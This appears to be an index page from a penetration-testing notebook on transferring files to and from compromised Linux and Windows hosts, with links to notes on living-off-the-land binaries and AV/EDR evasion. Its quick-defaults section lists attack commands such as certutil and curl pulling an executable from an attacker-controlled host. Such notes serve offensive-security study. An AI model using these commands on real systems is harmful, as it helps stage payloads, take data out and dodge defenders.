# 📤 FILE TRANSFER — HUB

> [!TLDR] The job
> **Tools in, loot out — quietly.**
>
> 🔄 Flow → [[🔄 _FT_Flow00]]  ·  🏠 [[README]]

---

## 🧭 NEED → NOTE

> [!question]- Expand
> | Need | Note |
> | :--- | :--- |
> | Onto a Linux host | [[🐧 01_Linux]] |
> | Onto a Windows host | [[🪟 02_Windows]] |
> | No tools / living off the land | [[🥷 08_LOLBins-FT]] |
> | Code-based (python/php/etc.) | [[💻 _Codes_File-TF]] |
> | Firewalled / encrypted channel | [[🔒 _09_ProtectedFile-Transfer]] |
> | Avoiding AV/EDR detection | [[🕵️ File Transfer Detection & Evasion]] |

---

> [!tip] Quick defaults
> - 🐧 Linux: `wget`/`curl` from your Python `http.server`.
> - 🪟 Windows: `certutil -urlcache -f http://you/f.exe f.exe` or PowerShell `iwr`.
> - 🥷 Locked down? SMB (`impacket-smbserver`) or base64 paste.
